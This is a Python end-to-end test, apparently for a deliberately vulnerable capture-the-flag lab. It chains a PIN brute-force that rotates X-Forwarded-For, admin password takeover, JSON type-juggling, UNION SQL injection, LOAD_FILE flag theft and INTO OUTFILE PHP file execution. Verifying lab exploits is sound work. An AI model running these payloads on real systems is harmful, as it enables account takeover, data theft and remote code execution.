#!/usr/bin/env python3
import http.cookiejar
import json
import os
import re
import secrets
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE_URL = os.environ.get("BASE_URL", "http://127.0.0.1:8080").rstrip("/")
EXPECTED_TEST_PIN = "0042"

cookies = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))


def request(path, method="GET", data=None, headers=None, allow_http_error=False):
    req = urllib.request.Request(
        BASE_URL + path,
        data=data,
        headers=headers or {},
        method=method,
    )
    try:
        with opener.open(req, timeout=20) as response:
            return response.status, response.read().decode("utf-8", "replace"), response.geturl()
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        if allow_http_error:
            return exc.code, body, exc.geturl()
        raise RuntimeError(f"{method} {path} returned HTTP {exc.code}: {body[:300]}") from exc


def csrf_token(html):
    match = re.search(r'<input[^>]*name="_token"[^>]*value="([^"]+)"', html, re.I)
    if not match:
        raise RuntimeError("Could not find a Laravel CSRF token in the returned page.")
    return match.group(1)


def post_form(path, values, headers=None):
    request_headers = {"Content-Type": "application/x-www-form-urlencoded"}
    request_headers.update(headers or {})
    body = urllib.parse.urlencode(values).encode()
    return request(path, method="POST", data=body, headers=request_headers)


def get_profile(sql_id):
    body = json.dumps({"id": sql_id, "secret": True}).encode()
    return request(
        "/api/getprofile",
        method="GET",
        data=body,
        headers={"Content-Type": "application/json"},
        allow_http_error=True,
    )


# Start the reset flow in one browser session.
status, page, _ = request("/reset")
assert status == 200
token = csrf_token(page)
status, page, _ = post_form("/reset", {"_token": token, "name": "admin"})
assert status == 200 and "four-digit PIN has been sent" in page
print("[PASS] Existing account starts a session-bound reset flow")

# Brute-force the four-digit PIN in the same Laravel session while rotating
# X-Forwarded-For. The deterministic CI PIN keeps this test bounded.
found_pin = None
for value in range(100):
    candidate = f"{value:04d}"
    status, body, _ = post_form(
        "/api/resettoken",
        {"name": "admin", "pin": candidate},
        {"X-Forwarded-For": f"203.0.113.{value + 1}"},
    )
    assert status == 200, f"PIN attempt {candidate} returned HTTP {status}"
    if "Pincode accepted" in body:
        found_pin = candidate
        break
    assert "Invalid Pincode" in body, f"Unexpected PIN response for {candidate}: {body[:300]}"
assert found_pin == EXPECTED_TEST_PIN, f"Expected test PIN {EXPECTED_TEST_PIN}, found {found_pin}"
status, page, _ = request("/reset")
assert status == 200 and "New Password" in page
token = csrf_token(page)
print(f"[PASS] X-Forwarded-For rotation brute-forces the session PIN ({value + 1} guesses)")

# Change the admin password, then authenticate normally.
password = "Altered-E2E-" + secrets.token_hex(8) + "!"
status, page, _ = post_form(
    "/changepw",
    {
        "_token": token,
        "password": password,
        "password_confirmation": password,
    },
)
assert status == 200 and "LOGIN" in page
status, page, _ = request("/login")
token = csrf_token(page)
status, page, final_url = post_form(
    "/login",
    {"_token": token, "name": "admin", "password": password},
)
assert status == 200 and "UHC Player List" in page and final_url.endswith("/dashboard")
print("[PASS] Reset password authenticates the admin and opens the player dashboard")

# Confirm the eight screenshot-backed UHC player rows remain available.
status, page, _ = request("/dashboard")
assert status == 200 and "big0us" in page and "bee" in page
print("[PASS] Authenticated dashboard renders the UHC player list")

# A JSON boolean true bypasses the loose profile-secret comparison.
status, body, _ = get_profile("0 union select 111,222,333-- -")
assert status == 200 and body.strip() == "333", f"UNION reflection failed: HTTP {status}, {body[:300]!r}"
print("[PASS] JSON boolean type juggling reaches the three-column UNION query")

# Retrieve the Web Flag through the same profile endpoint and MySQL FILE privilege.
flag_path = Path(__file__).resolve().parents[1] / "flags" / "web.txt"
expected_flag = flag_path.read_text(encoding="utf-8").strip()
payload = "-1 UNION SELECT 111,222,LOAD_FILE('/var/lib/altered/web.txt')-- -"
status, body, _ = get_profile(payload)
assert status == 200 and body.strip() == expected_flag, f"LOAD_FILE did not return the Web Flag: HTTP {status}, {body[:300]!r}"
print("[PASS] Player-path SQL injection reads the Web Flag with LOAD_FILE")

# Exercise INTO OUTFILE through the vulnerable profile endpoint, then let PHP-FPM execute it.
filename = "__altered_e2e_" + secrets.token_hex(6) + ".php"
php_source = b'<?php echo "altered-outfile-e2e-ok"; ?>'
payload = (
    "-1 UNION SELECT 111,222,0x"
    + php_source.hex()
    + " INTO OUTFILE '/srv/altered/public/"
    + filename
    + "'"
)
get_profile(payload)  # The target may return HTTP 500 after MySQL has written the file.
status, body, _ = request("/" + filename, allow_http_error=True)
assert status == 200 and "altered-outfile-e2e-ok" in body, (
    f"MySQL-created PHP file did not execute: HTTP {status}, {body[:300]!r}"
)
print("[PASS] Player-path SQL injection writes a PHP file that PHP-FPM executes")
